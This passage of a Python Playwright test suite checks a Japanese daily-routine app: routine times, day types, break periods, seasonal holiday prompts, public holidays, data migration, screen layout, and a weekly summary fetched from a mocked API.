        self.assertEqual((r["weekday"]["sleep"], r["weekday"]["work"]), ({"start": "23:00", "min": 450}, {"start": "09:00", "min": 540}))
        self.assertEqual((r["holiday"]["sleep"], r["holiday"]["work"], r["holiday"]["breakfast"]["start"], r["holidays"]), ({"start": "00:30", "min": 510}, None, "09:30", [0]))
        t = r["types"][0]
        self.assertEqual((t["name"], t["days"], t["pattern"]["sleep"], t["pattern"]["work"], t["pattern"]["lunch"]), ("早番の日", [1, 6], {"start": "23:00", "min": 360}, {"start": "07:00", "min": 540}, r["weekday"]["lunch"]))

    def test_setup_type_without_weekday(self):
        """初期設定で足す型は、曜日を決めなくてもよい（D-252）。曜日なしの型は、月の画面で選んだ日だけに使う"""
        page, calls = self.setup_page()
        self.setup_to_level(page)
        for now in ("sleep", "day", "meal"):
            self.setup_next(page, now)
        self.setup_next(page, "vary")
        page.click("#setup-vary [data-vary=yes]")
        self.setup_next(page, "types")
        page.click("#setup-kind [data-kind=type]")
        page.fill("#setup-type-name", "早番の日")
        page.click("[data-diff=work_start] .diff-row")
        page.fill("[data-diff=work_start] input", "07:00")
        page.click("#setup-start")
        page.wait_for_function("document.body.dataset.state === 'ready'", timeout=10_000)
        self.assertEqual(page.evaluate("Routine.load().types.map((t) => [t.name, t.days, t.pattern.work.start])"), [["早番の日", [], "07:00"]])
        self.assertEqual(page.evaluate("[0, 1, 2, 3, 4, 5, 6].map((n) => Routine.typeOf(addDays(parseDay('2026-11-08'), n)))"), ["holiday", *["weekday"] * 5, "holiday"])
        page.evaluate("Routine.setDayType(parseDay('2026-11-12'), 't1')")
        self.assertEqual(page.evaluate("['2026-11-12', '2026-11-19'].map((d) => Routine.timesFor(parseDay(d)).work_start)"), ["07:00", "09:00"])

    def test_routine_panel_order_is_same_with_or_without_added_type(self):
        """毎日の時刻の並び（D-253）：区分 → 曜日 → 時刻 → 共通の設定。型を足しても足さなくても同じ。曜日は、開いている区分にする曜日を出す"""
        page = self.clock_page(10, 0, "#schedule")
        page.click("#routine-open")
        order = lambda: page.evaluate("[...document.querySelectorAll('#routine-times > *, #routine-common > *, #routine-status')].map((e) => e.id || e.className)")
        want = ["routine-modes", "routine-days-note", "routine-holidays", "routine-strip", "routine-list", "routine-break-add", "routine-daytime", "routine-status"]
        before = order()
        self.assertEqual([x for x in before if x in want], want)
        head = lambda: (page.text_content("#routine-holidays-label"), page.eval_on_selector_all("#routine-holidays [aria-pressed=true]", "els => els.map((e) => e.textContent).join('')"), page.evaluate("document.getElementById('routine-holidays').offsetTop"))
        top = head()[2]
        self.assertEqual(head()[:2], ("曜日", "月火水木金"))
        page.click("#routine-holidays [aria-label=月曜日を平日にする]")  # 平日から外した曜日は休日に
        self.assertEqual((head()[1], page.text_content("#routine-status")), ("火水木金", "月曜日を「休日」にしました"))
        page.click("#routine-mode-holiday")
        self.assertEqual(head(), ("曜日", "日月土", top))
        page.click("#routine-holidays [aria-label=月曜日を休日にする]")
        self.assertEqual((head()[1], page.text_content("#routine-status")), ("日土", "月曜日を「平日」にしました"))
        page.click("#routine-type-add")
        page.fill("#routine-type-name", "早番の日")
        page.click("#routine-type-save")
        self.assertEqual((order(), head()[:2]), (before, ("曜日", "")))
        top = head()[2]  # 足すと区分が2行になることがある。切り替えでは動かない
        page.click("#routine-holidays [aria-label=水曜日を早番の日にする]")
        page.click("#routine-mode-weekday")
        self.assertEqual(head()[1:], ("月火木金", top))
        page.click("#routine-holidays [aria-label=水曜日を平日にする]")
        self.assertEqual((head()[1], page.evaluate("Routine.load().types[0].days")), ("月火水木金", []))

    def real_lines(self, key, cond):
        """本物のセリフ（app/data/dialogue.json）の、その条件の文（3つの関係性すべて）"""
        real = json.loads((APP_DIR / "data" / "dialogue.json").read_text(encoding="utf-8"))
        c = next(c for c in real[key]["conditions"] if c["id"] == cond)
        return c["lines"] + c.get("lines_friend", []) + c.get("lines_sweet", [])

    def season_page(self, month, day, extra=""):
        init = "localStorage.setItem('db.scenes', JSON.stringify({ first: '2026-11-01', since: '2026-11-01', shown: {} }));" + extra
        page = self.clock_page(10, 0, month=month, day=day, init_script=init)
        page.goto(self.base + "real/index.html?mode=standalone")
        page.wait_for_function("dialogue !== null")
        return page

    def test_season_ask_yearend_candidate_adds_break(self):
        """連休を聞く（D-191）：年末の2週間前からホームで聞く。候補を押すと休みの期間に入り、もう聞かない"""
        page = self.season_page(12, 21)
        self.assertTrue(page.is_visible("#bubble-season"))
        self.assertIn(page.text_content("#bubble-text"), self.real_lines("season_ask", "ask_yearend"))
        self.assertEqual(page.text_content("#season-candidate"), "12/29〜1/3")
        page.click("#season-candidate")
        self.assertTrue(page.is_hidden("#bubble-season"))
        self.assertIn(page.text_content("#bubble-text"), [x.replace("{range}", "12/29〜1/3") for x in self.real_lines("season_ask", "added")])
        self.assertEqual(json.loads(page.evaluate("localStorage.getItem('db.routine')"))["breaks"], [{"start": "2026-12-29", "end": "2027-01-03"}])
        self.assertEqual(page.evaluate("Routine.typeOf(parseDay('2026-12-30'))"), "holiday")
        self.assertIsNone(page.evaluate("Season.due(new Date())"))

    def test_season_ask_timing_later_none_and_pick(self):
        """連休を聞く（D-191）：2週間より前は聞かない。「まだ決まっていない」は1週間後に1回だけ。「今年はない」は聞かない。「日付を選ぶ」は休みの期間の入力を開く。なしの人には聞かない"""
        page = self.season_page(12, 14)
        self.assertIsNone(page.evaluate("Season.due(new Date())"))  # 12/29 の2週間前（12/15）より前
        self.assertTrue(page.is_hidden("#bubble-season"))
        page = self.season_page(12, 15)
        self.assertTrue(page.is_visible("#bubble-season"))
        page.click("#season-later")
        self.assertIn(page.text_content("#bubble-text"), self.real_lines("season_ask", "later"))
        self.assertIsNone(page.evaluate("Season.due(new Date())"))
        self.assertIsNone(page.evaluate("Season.due(new Date(2026, 11, 21, 10))"))
        self.assertTrue(page.evaluate("Season.due(new Date(2026, 11, 22, 10)).again"))
        state = page.evaluate("localStorage.getItem('db.season')")
        page = self.season_page(12, 22, f"localStorage.setItem('db.season', {json.dumps(state)});")
        self.assertIn(page.text_content("#bubble-text"), [x.replace("{season}", "年末") for x in self.real_lines("season_ask", "again")])
        # 2回目に聞いたときも「まだ決まっていない」：もう聞かないので、別の文（later_last。D-214）
        page.click("#season-later")
        self.assertIn(page.text_content("#bubble-text"), self.real_lines("season_ask", "later_last"))
        self.assertTrue(page.is_hidden("#bubble-season"))
        self.assertIsNone(page.evaluate("Season.due(new Date(2026, 11, 28, 10))"))
        # 1回目に答えず閉じていて、2回目で初めて押したときも、もう聞かないので later_last
        asked = json.dumps(json.dumps({"yearend-2026": {"answer": "asked", "at": "2026-12-15"}}))
        page = self.season_page(12, 22, f"localStorage.setItem('db.season', {asked});")
        self.assertIn(page.text_content("#bubble-text"), [x.replace("{season}", "年末") for x in self.real_lines("season_ask", "again")])
        page.click("#season-later")
        self.assertIn(page.text_content("#bubble-text"), self.real_lines("season_ask", "later_last"))
        page = self.season_page(12, 22, f"localStorage.setItem('db.season', {json.dumps(state)});")
        page.click("#season-pick")
        page.wait_for_selector("#routine-break-form:not([hidden])")
        self.assertEqual((page.input_value("#routine-break-start"), page.input_value("#routine-break-end")), ("2026-12-29", "2027-01-03"))
        self.assertTrue(page.is_visible("#routine-break-form"))  # 「休み・過ごし方」のタブに替えて開く（D-263）
        self.assertIsNone(page.evaluate("Season.due(new Date(2026, 11, 28, 10))"))  # もう一度聞いたので、それきり
        page = self.season_page(7, 30)
        self.assertEqual(page.text_content("#season-candidate"), "8/13〜8/16")
        page.click("#season-none")
        self.assertIsNone(page.evaluate("Season.due(new Date(2026, 7, 10, 10))"))
        school = self.season_page(7, 6, "localStorage.setItem('db.prefs', JSON.stringify({ daytime: 'school' }));")
        self.assertEqual(school.text_content("#season-candidate"), "7/20〜8/31")
        none = self.season_page(12, 21, "localStorage.setItem('db.prefs', JSON.stringify({ daytime: 'none' }));")
        self.assertIsNone(none.evaluate("Season.due(new Date())"))
        already = self.season_page(12, 21, "localStorage.setItem('db.routine', JSON.stringify({ breaks: [{ start: '2026-12-26', end: '2027-01-04' }] }));")
        self.assertIsNone(already.evaluate("Season.due(new Date())"))

    def test_break_period_makes_weekdays_holiday(self):
        """休みの期間（D-189）：期間の中の平日は休日の時刻（仕事なし）。足す・消す、まちがった期間は足さない、終わって60日たったものは消す"""
        old = "localStorage.setItem('db.routine', JSON.stringify({ breaks: [{ start: '2026-08-10', end: '2026-09-01' }, { start: '2026-11-02', end: '2026-11-05' }] }))"
        page = self.clock_page(10, 0, "#schedule", day=10, init_script=old)
        self.assertEqual(json.loads(page.evaluate("localStorage.getItem('db.routine')"))["breaks"], [{"start": "2026-11-02", "end": "2026-11-05"}])
        self.assertEqual(page.evaluate("Routine.typeOf(parseDay('2026-11-04'))"), "holiday")
        self.assertEqual(page.evaluate("Routine.typeOf(parseDay('2026-11-11'))"), "weekday")
        page.click("#routine-open")
        page.click("#routine-tabs [data-tab=common]")
        self.assertEqual(page.locator("#routine-breaks li").count(), 0)  # 過ぎた期間は出さない
        self.assertTrue(page.is_hidden("#routine-break-form"))
        page.click("#routine-break-add")
        self.assertTrue(page.is_hidden("#routine-break-add"))
        self.assertEqual(page.text_content("#routine-break-start-text"), "11/10(火)")

        def add(start, end):
            page.fill("#routine-break-start", start)
            page.fill("#routine-break-end", end)
            page.click("#routine-break-save")
            return page.text_content("#routine-status")
        self.assertEqual(add("2026-11-13", "2026-11-12"), "終わりの日は、始まりの日以降にしてください")
        self.assertEqual(add("2026-11-01", "2026-11-03"), "過ぎた期間は追加できません")
        self.assertEqual(add("2026-11-11", "2027-02-15"), "1つの期間は92日までにしてください")
        self.assertEqual(add("2026-11-11", "2026-11-13"), "11/11(水)〜11/13(金)を休みの期間にしました")
        self.assertTrue(page.is_hidden("#routine-break-form"))
        self.assertEqual(page.text_content("#routine-breaks li .break-range"), "11/11(水)〜11/13(金)")
        self.assertEqual(page.text_content("#routine-breaks li .break-days"), "3日間")
        self.assertEqual(page.evaluate("Routine.typeOf(parseDay('2026-11-12'))"), "holiday")
        self.assertIsNone(page.evaluate("Routine.timesFor(parseDay('2026-11-12')).work_start"))
        self.assertEqual(page.evaluate("Routine.typeOf(parseDay('2026-11-16'))"), "weekday")
        page.evaluate("RoutineDay.open({ id: 'wake', title: '起床', day: '2026-11-12' })")
        self.assertIn("休日（休みの期間）の時刻", page.text_content("#routine-day-base"))
        page.click("#routine-day-close")
        page.click("#routine-breaks li button:text-is('削除')")
        self.assertEqual(page.text_content("#routine-status"), "11/11(水)〜11/13(金)の休みの期間を削除しました")
        self.assertEqual(page.locator("#routine-breaks li").count(), 0)
        self.assertEqual(page.evaluate("Routine.typeOf(parseDay('2026-11-12'))"), "weekday")

    def test_routine_settings_change_and_persist(self):
        page = self.clock_page(12, 30, "#schedule")
        self.assertTrue(page.is_hidden("#routine-panel"))  # ふだんは閉じている（D-060 ⑭）
        page.click("#routine-open")
        self.assertEqual(page.get_attribute("#routine-open", "aria-expanded"), "true")
        self.assertEqual(page.text_content("#routine-list li[data-band=lunch] .band-time"), "12:00–12:30")  # 1行で読む（D-157）
        self.assertEqual(page.get_attribute("#routine-mode-weekday", "aria-pressed"), "true")
        self.band(page, "lunch")
        self.assertEqual(page.text_content("#routine-band-name"), "昼食（平日）")
        self.assertEqual(page.input_value("#routine-band-start"), "12:00")
        page.fill("#routine-band-start", "13:30")
        page.dispatch_event("#routine-band-start", "change")
        self.assertIn("保存しました", page.text_content("#routine-status"))
        self.assertEqual(page.input_value("#routine-band-end"), "14:00")
        self.assertEqual(json.loads(page.evaluate("localStorage.getItem('db.routine')"))["weekday"]["lunch"], {"start": "13:30", "min": 30})  # 開始＋長さ（D-155）
        page.click("#routine-band-close")
        self.assertTrue(page.is_hidden("#routine-band"))
        self.assertEqual(page.text_content("#routine-list li[data-band=lunch] .band-time"), "13:30–14:00")
        page.evaluate("location.hash = '#home'")
        self.assertEqual(self.docked(page), ["work_start", "lunch", "break"])  # 昼食の時間帯は 12:30〜16:30 になる
        self.assertEqual(page.text_content(".next-title"), "昼食")
        self.assertEqual(page.text_content(".next-time"), "13:30")
        # 休日：仕事はなし。「記録と声掛けに使う」をオフにすると「なし」（D-169）
        page.evaluate("location.hash = '#schedule'")
        page.click("#routine-mode-holiday")
        self.assertEqual(page.text_content("#routine-list li[data-band=work] .band-time"), "なし")
        self.band(page, "work")
        self.assertEqual(page.get_attribute("#routine-band-use", "aria-checked"), "false")
        self.assertTrue(page.is_disabled("#routine-band-start"))
        self.assertTrue(page.is_disabled("#routine-band-end"))
        self.assertEqual(page.text_content("#routine-band-use-label"), "記録と声掛けに使う")
        page.click("#routine-band-close")
        self.band(page, "breakfast")
        page.click("#routine-band-use")  # 休日の朝食をなしに
        self.assertEqual(page.get_attribute("#routine-band-use", "aria-checked"), "false")
        self.assertEqual(page.input_value("#routine-band-end"), "")
        self.assertEqual(page.text_content("#routine-band-len"), "なし")
        page.click("#routine-band-close")
        days = page.eval_on_selector_all("#routine-holidays .cut-btn", "els => els.map(e => e.getAttribute('aria-pressed'))")
        self.assertEqual(days, ["true", "false", "false", "false", "false", "false", "true"])
        page.click("#routine-holidays .cut-btn:nth-child(2)")  # 月曜も休日に
        page.reload()
        page.wait_for_function("dialogue !== null")
        r = json.loads(page.evaluate("localStorage.getItem('db.routine')"))
        self.assertEqual([r["holidays"], r["holiday"]["breakfast"], r["weekday"]["lunch"]["start"]], [[0, 1, 6], None, "13:30"])
        page.evaluate("location.hash = '#home'")
        self.assertNotIn("work_start", self.docked(page))  # 11/9 は月曜＝休日になった
        page.evaluate("location.hash = '#schedule'")
        page.click("#routine-open")
        page.wait_for_selector("#routine-panel", state="visible")
        sizes = page.eval_on_selector_all("#routine-list button, #routine-holidays button",
                                          "els => els.map((b) => { const r = b.getBoundingClientRect(); return [Math.round(r.width), Math.round(r.height)]; })")
        self.assertTrue(all(w >= 44 and h >= 44 for w, h in sizes), sizes)

    def test_routine_bands_migrate_from_points(self):
        """毎日の時刻を開始＋長さに（D-155）。版 3 の8つの時刻から長さを逆算し、利用者の入力なしで引き継ぐ。片方だけのものは既定の長さ"""
        old = {"weekday": {"wake": "06:30", "breakfast": "07:00", "work_start": "08:45", "lunch": "12:00", "work_end": "17:30",
                           "dinner": "19:00", "bath": "21:00", "sleep": "23:00"},
               "holiday": {"wake": "09:00", "breakfast": None, "work_start": None, "lunch": "12:30", "work_end": "15:00",
                           "dinner": "19:30", "bath": "22:00", "sleep": "00:30"},
               "holidays": [0, 6], "publicHolidays": True}
        init = "localStorage.setItem('db.meta', JSON.stringify({schema: 3})); localStorage.setItem('db.routine', %s)" % json.dumps(json.dumps(old))
        page = self.clock_page(10, 0, init_script=init)
        r = json.loads(page.evaluate("localStorage.getItem('db.routine')"))
        self.assertEqual(json.loads(page.evaluate("localStorage.getItem('db.meta')"))["schema"], 7)
        self.assertEqual(r["weekday"], {"sleep": {"start": "23:00", "min": 450}, "breakfast": {"start": "07:00", "min": 30},
                                        "work": {"start": "08:45", "min": 525}, "lunch": {"start": "12:00", "min": 30},
                                        "dinner": {"start": "19:00", "min": 30}, "bath": {"start": "21:00", "min": 30}})
        self.assertEqual(r["holiday"]["sleep"], {"start": "00:30", "min": 510})
        self.assertEqual(r["holiday"]["work"], {"start": "07:00", "min": 480})  # 終わりだけ → 既定の8時間で始まりを補う
        self.assertIsNone(r["holiday"]["breakfast"])
        # 前と同じ8つの時刻が計算で出る（11/9 は月曜＝平日）
        times = page.evaluate("Routine.timesFor(parseDay('2026-11-10'))")
        self.assertEqual(times, {"wake": "06:30", "breakfast": "07:00", "work_start": "08:45", "lunch": "12:00", "work_end": "17:30",
                                 "dinner": "19:00", "bath": "21:00", "sleep": "23:00"})

    def test_sleep_follows_the_wake_day(self):
        """睡眠は起きる日の区分で決める（D-155。Q1）：金曜の夜は休日の睡眠、日曜の夜は平日の睡眠。月曜の起床は平日の時刻"""
        routine = {"weekday": {"sleep": {"start": "23:00", "min": 420}}, "holiday": {"sleep": {"start": "01:00", "min": 540}, "work": None},
                   "holidays": [0, 6], "publicHolidays": False}
        init = "localStorage.setItem('db.routine', %s)" % json.dumps(json.dumps(routine))
        page = self.clock_page(10, 0, day=13, init_script=init)  # 11/13 金曜
        got = page.evaluate("""() => ['2026-11-13', '2026-11-14', '2026-11-15', '2026-11-16']
          .map((d) => { const t = Routine.timesFor(parseDay(d)); return [t.wake, t.sleep]; })""")
        self.assertEqual(got, [["06:00", "01:00"],   # 金：起床は平日、夜は土曜の朝の睡眠（休日）
                               ["10:00", "01:00"],   # 土：起床は休日
                               ["10:00", "23:00"],   # 日：夜は月曜の朝の睡眠（平日）
                               ["06:00", "23:00"]])  # 月：起床は平日

    def test_routine_band_length_changes_end(self):
        """どの項目も「始まり → 終わり」の2つの時刻で入れる（D-169。睡眠は 就寝 → 起床）。始まりを変えても長さはそのまま、終わりを変えると長さが変わる。
        長さの幅の外は知らせて戻す。オフにしてオンに戻すと前の値。スプレッドシートには8つの時刻で送る"""
        page = self.clock_page(12, 30, "#schedule")
        page.click("#routine-open")
        self.assertIn("翌朝が平日", page.text_content("#routine-list li[data-band=sleep]"))
        set_end = lambda v: (page.fill("#routine-band-end", v), page.dispatch_event("#routine-band-end", "change"))
        self.band(page, "work")
        self.assertEqual([page.input_value("#routine-band-start"), page.input_value("#routine-band-end")], ["09:00", "18:30"])
        self.assertEqual(page.text_content("#routine-band-time-label"), "始まり → 終わり")
        self.assertIn("9時間30分", page.text_content("#routine-band-len"))
        set_end("17:00")
        self.assertIn("8時間", page.text_content("#routine-band-len"))
        page.fill("#routine-band-start", "10:00")  # 開始を変えても長さはそのまま
        page.dispatch_event("#routine-band-start", "change")
        self.assertEqual(page.input_value("#routine-band-end"), "18:00")
        page.click("#routine-band-close")
        self.band(page, "sleep")
        self.assertEqual(page.text_content("#routine-band-name"), "睡眠（翌朝が平日）")
        self.assertEqual(page.text_content("#routine-band-time-label"), "就寝 → 起床")
        self.assertEqual(page.get_attribute("#routine-band-end", "aria-label"), "起床")
        set_end("06:30")  # 23:30 → 06:30（次の日）
        self.assertIn("7時間", page.text_content("#routine-band-len"))
        self.assertEqual(page.text_content("#routine-band-len"), "7時間（就寝をずらすと起床もずれます）")  # 短く言う（D-169）
        page.click("#routine-band-close")
        self.assertEqual(page.evaluate("Routine.timesFor(parseDay('2026-11-10'))")["wake"], "06:30")
        self.assertEqual(page.evaluate("Routine.timesFor(parseDay('2026-11-09'))")["work_end"], "18:00")
        self.assertEqual(json.loads(page.evaluate("localStorage.getItem('db.routine')"))["weekday"]["work"], {"start": "10:00", "min": 480})
        # 食事・入浴も同じ入れ方。長さの幅（5分〜3時間）の外は保存しない
        self.band(page, "bath")
        self.assertEqual(page.query_selector_all("#routine-band select, #routine-band-chips"), [])
        set_end("23:30")
        self.assertEqual(json.loads(page.evaluate("localStorage.getItem('db.routine')"))["weekday"]["bath"], {"start": "22:30", "min": 60})
        set_end("02:30")
        self.assertIn("5分〜3時間", page.text_content("#routine-band-status"))
        self.assertEqual(page.input_value("#routine-band-end"), "23:30")  # 戻す
        set_end("23:20")
        self.assertEqual(page.text_content("#routine-band-status"), "")
        self.assertEqual(json.loads(page.evaluate("localStorage.getItem('db.routine')"))["weekday"]["bath"], {"start": "22:30", "min": 50})
        # オフ → オンで前の値に戻る
        page.click("#routine-band-use")
        self.assertIsNone(json.loads(page.evaluate("localStorage.getItem('db.routine')"))["weekday"]["bath"])
        page.click("#routine-band-use")
        self.assertEqual(json.loads(page.evaluate("localStorage.getItem('db.routine')"))["weekday"]["bath"], {"start": "22:30", "min": 50})
        page.click("#routine-band-close")
        self.assertEqual(page.text_content("#routine-list li[data-band=bath] .band-sub"), "50分")
        rows = page.evaluate("Routine.pointsOf(Routine.load().weekday)")
        self.assertEqual(rows, {"wake": "06:30", "breakfast": "07:30", "work_start": "10:00", "lunch": "12:00", "work_end": "18:00",
                                "dinner": "19:30", "bath": "22:30", "sleep": "23:30"})

    def test_routine_strip_draws_bands(self):
        """1日の帯（D-157）：0時をまたぐ睡眠は両端に分け、仕事の中の昼食は上に細く。輪と同じ色"""
        page = self.clock_page(12, 30, "#schedule")
        page.click("#routine-open")
        self.assertEqual(page.text_content("#routine-strip .strip-cap"), "平日の1日")  # 「重なりもここで見える」はなくした（D-169）
        segs = page.eval_on_selector_all("#routine-strip-bar .strip-seg", "els => els.map((e) => [e.dataset.band, e.classList.contains('on'), e.style.left, e.style.width])")
        self.assertIn(["sleep", False, "97.9167%", "2.08333%"], segs)
        self.assertIn(["sleep", False, "0%", "29.1667%"], segs)
        self.assertIn(["lunch", True, "50%", "2.08333%"], segs)
        self.assertIn(["work", False, "37.5%", "39.5833%"], segs)
        self.assertEqual(page.eval_on_selector("#routine-strip-bar [data-band=work]", "e => e.style.background"), "var(--ring-c2)")

    def test_routine_panel_fits_six_rows_on_se(self):
        """SE（375×667）で6行がそろって見え、横にはみ出さない"""
        page = self.clock_page(10, 0, "#schedule", size=(375, 667), safe=(20, 0))
        page.click("#routine-open")
        h = page.eval_on_selector("#routine-list", "e => e.getBoundingClientRect().height")
        self.assertLessEqual(h, 6 * 66)
        self.assertLessEqual(page.evaluate("document.documentElement.scrollWidth"), 375)
        self.band(page, "breakfast")
        self.assertLessEqual(page.evaluate("document.documentElement.scrollWidth"), 375)

    def test_public_holidays_use_holiday_times(self):
        """祝日も休日の時刻（D-094）。決まりで計算した祝日・振替休日・国民の休日。設定でオフにできる"""
        page = self.clock_page(9, 30, day=23)  # 2026-11-23（月）勤労感謝の日
        names = page.evaluate("""() => ['2026-11-23', '2026-11-24', '2026-05-06', '2026-09-22', '2026-03-20', '2027-03-22', '2026-02-03']
          .map((d) => JpHoliday.nameOf(parseDay(d)))""")
        self.assertEqual(names, ["勤労感謝の日", None, "振替休日", "国民の休日", "春分の日", "振替休日", None])  # 節分などの行事は入れない
        self.assertNotIn("work_start", self.docked(page))
        self.assertEqual(page.evaluate("Routine.typeOf(parseDay('2026-11-24'))"), "weekday")
        page.evaluate("location.hash = '#schedule'")
        page.click("#routine-open")
        page.click("#routine-tabs [data-tab=common]")
        self.assertEqual(page.get_attribute("#routine-public", "aria-checked"), "true")
        page.click("#routine-public")
        self.assertEqual(page.get_attribute("#routine-public", "aria-checked"), "false")
        self.assertFalse(json.loads(page.evaluate("localStorage.getItem('db.routine')"))["publicHolidays"])
        page.evaluate("location.hash = '#home'")
        self.assertIn("work_start", self.docked(page))  # オフなら祝日も平日の時刻
        page.evaluate("location.hash = '#schedule'")
        page.click("#routine-public")
        page.click(self.routine_row(page, "2026-11-23", "起床"))
        self.assertIn("休日（勤労感謝の日）の時刻", page.text_content("#routine-day-base"))

    def test_wake_line_depends_on_planned_time(self):
        for (h, m), cond in (((6, 30), "early"), ((7, 10), "on_time"), ((7, 40), "late")):
            with self.subTest(cond=cond):
                page = self.clock_page(h, m)
                page.click(".act[data-record=wake]")
                self.assertIn(page.text_content("#bubble-text"), self.lines_of("morning_wake", cond))

    def test_routine_settings_fit_on_small_screen(self):
        page = self.clock_page(10, 0, "#schedule", size=(375, 667), safe=(20, 0))
        page.click("#routine-open")
        self.assertLessEqual(page.evaluate("document.documentElement.scrollWidth"), 375)

    # ---------- 声掛けの通知予約（D-049） ----------
    def voice_page(self, hour, minute=0, day=9, init=""):
        calls = []
        def respond(path, method):
            return (200, {"ok": True, "subscribed": True, "queue": []})
        def handler(route):
            req = route.request
            if req.method == "OPTIONS":
                route.fulfill(status=204, headers=self.CORS)
                return
            path = req.url.split("/api/", 1)[1]
            if path != "status":
                calls.append((path, json.loads(req.post_data) if req.post_data else None))
            route.fulfill(status=200, content_type="application/json", headers=self.CORS, body=json.dumps(respond(path, req.method)[1]))
        page = self.routed_timer_page(calls, handler=handler, hour=hour, minute=minute, voice=True)
        return page, calls

    # ---------- 先週のひとこと（D-058） ----------
    def weekly_page(self, reports, day=16, hour=21, reply=None, extra_init="", fail=False, view="summary"):
        calls = []
        def handler(route):
            req = route.request
            if req.method == "OPTIONS":
                route.fulfill(status=204, headers=self.CORS)
                return
            path = req.url.split("/api/", 1)[1]
            if path == "weekly":
                calls.append(json.loads(req.post_data))
                if fail:
                    route.fulfill(status=503, content_type="application/json", headers=self.CORS, body=json.dumps({"error": "準備ができていません"}))
                    return
                body = json.loads(req.post_data)
                route.fulfill(status=200, content_type="application/json", headers=self.CORS,
                              body=json.dumps(reply or {"ok": True, "week": body["week"], "v": "weekly-v2", "tone": body["tone"], "cached": False, "parts": self.WEEK_PARTS}))
                return
            route.fulfill(status=200, content_type="application/json", headers=self.CORS, body='{"ok":true,"subscribed":true,"queue":[]}')
        init = "localStorage.setItem('db.reports', %s);" % json.dumps(json.dumps(reports)) + extra_init
        ctx = self.browser.new_context(permissions=["notifications"], viewport={"width": 393, "height": 852})
        self.addCleanup(ctx.close)
        ctx.add_init_script(READY)
        ctx.add_init_script(VISIBILITY)
        ctx.add_init_script("localStorage.setItem('push.device', JSON.stringify({ id: 'tok', secret: '123', weekly: true, consent: 3 })); if (!localStorage.getItem('db.prefs')) localStorage.setItem('db.prefs', JSON.stringify({ voice: false }));" + init)
        ctx.route(self.WORKER + "/**", handler)
        page = ctx.new_page()
        errors = []
        page.on("pageerror", lambda e: errors.append(str(e)))
        self.addCleanup(lambda: self.assertEqual(errors, [], "JSエラーが出ている"))
        page.clock.install(time=datetime(2026, 11, day, hour, 0, 0))
        page.goto(self.base + "index.html?mode=standalone#" + view)  # 週のひとことは週次サマリーに出す（D-114）
        page.wait_for_function("dialogue !== null", timeout=3_000)
        return page, calls

    WEEK_PARTS = {"headline": "月曜の資料作りから始まって、金曜は片づけまで済ませた。", "items": [{"text": "疲れたと書いた日が2日あった。", "days": ["月", "金"]}],
                  "next": {"text": "金曜のメモどおり、買い物から始めるといい。", "days": ["金"]}, "aside": None, "safety": False}
    WEEK_REPORTS = {"2026-11-09": {"mood": "tired", "done": "資料作り", "savedAt": 1}, "2026-11-11": {"mood": "normal", "done": "会議", "left": "見積もり", "savedAt": 2},
                    "2026-11-13": {"mood": "tired", "done": "片づけ", "tomorrow": "買い物", "savedAt": 3}}

    def test_weekly_comment_made_once_after_week_ends(self):
        """週報（D-148。prompt §3）：日ごと・欄ごとに印で区切って送る。押した記録だけ、数はアプリが数える。声掛けの数・記録が無かった分は送らない。
        決まった形（ひとこと・この週のこと・来週へ）で出し、端末に控えて同じ週は作らない"""
        page, calls = self.weekly_page(self.WEEK_REPORTS, extra_init="localStorage.setItem('db.records', JSON.stringify({ '2026-11-09': { wake: { time: '07:40', at: 1 }, break: [{ time: '15:00', at: 2 }], dinner: { skipped: true, at: 3 }, sleep: { time: '01:30', at: 4 } }, '2026-11-14': { wake: { time: '09:30', at: 5 } } }));")
        page.wait_for_selector("#weekly", state="visible", timeout=5_000)
        self.assertEqual(len(calls), 1)
        c = calls[0]
        self.assertEqual((c["v"], c["week"], c["tone"], c["level"]), ("weekly-v2", "2026-11-09", "client", "short"))  # 先週の月曜。3日だが80字未満なので短い版
        self.assertEqual(c["days"], ["月", "水", "金", "土"])  # 日報か記録がある曜日（根拠の曜日の確かめ）
        x = c["input"]
        for part in ('<mode>依頼人</mode>', '<level>short</level>', '<aside_allowed>yes</aside_allowed>', '<unfinished>なし</unfinished>',
                     '日報を書いた日：3日（月・水・金）', '中身のある日：3日', '調子：元気0・ふつう1・疲れた2・未記入4',
                     '調子の並び：月 疲れた／火 未記入／水 ふつう／木 未記入／金 疲れた／土 未記入／日 未記入', '「疲れた」の最長の連続：1日（月）',
                     '就寝の記録：1日分。1時を過ぎた日：1日（月）', '完了したタスク：0件',
                     '<day w="月" date="11/9">\n<mood>疲れた</mood>\n<log label="できごと">資料作り</log>\n<life>起床 07:40、休憩1回、夕食なし（本人が選んだ）、就寝 01:30</life>\n</day>',
                     '<day w="火" date="11/10">\n<report>なし</report>\n</day>', '<left label="やり残したこと（旧）">見積もり</left>', '<memo label="明日へのメモ">買い物</memo>',
                     '<day w="土" date="11/14">\n<report>なし</report>\n<life>起床 09:30</life>\n</day>'):
            self.assertIn(part, x)
        for word in ("声掛け", "記録が無かった", "使わなかった", "previous_week", "前の週との違い"):
            self.assertNotIn(word, x)
        self.assertNotIn("summary", c)  # 前の送信サーバー向けの形は送らない（D-185）
        self.assertEqual(page.text_content("#summary-review-title"), "先週のふりかえり11/9(月)〜11/15(日)")
        self.assertEqual(page.text_content("#weekly-line"), "月曜の資料作りから始まって、金曜は片づけまで済ませた。")
        self.assertEqual(page.eval_on_selector_all("#weekly-item-list li", "els => els.map((e) => e.textContent)"), ["疲れたと書いた日が2日あった。（月・金）"])
        self.assertEqual(page.text_content("#weekly-next-text"), "金曜のメモどおり、買い物から始めるといい。（金）")
        self.assertTrue(page.is_hidden("#weekly-aside"))
        stored = json.loads(page.evaluate("localStorage.getItem('db.weekly')"))["2026-11-09"]
        self.assertEqual((stored["tone"], stored["v"], stored["level"]), ("client", "weekly-v2", "short"))
        page.reload()
        page.wait_for_function("dialogue !== null")
        self.assertTrue(page.is_visible("#weekly"))
        page.wait_for_timeout(300)
        self.assertEqual(len(calls), 1)  # 端末に控えたので、もう呼ばない
        self.assertTrue(page.is_hidden("#weekly-redo"))  # 話し方は同じ
        # 一言をオフにしても、週報は出る（別の設定）
        page.evaluate("location.hash = '#set-kiinichi'")
        page.click("#pref-lines")
        page.evaluate("location.hash = '#summary'")
        self.assertTrue(page.is_visible("#weekly"))
        page.evaluate("location.hash = '#set-weekly'")
        page.click("#pref-weekly")  # 週報の作成をオフにすると出さない
        page.evaluate("location.hash = '#summary'")
        self.assertTrue(page.is_hidden("#weekly"))

    def test_summary_mark_only_while_unread(self):
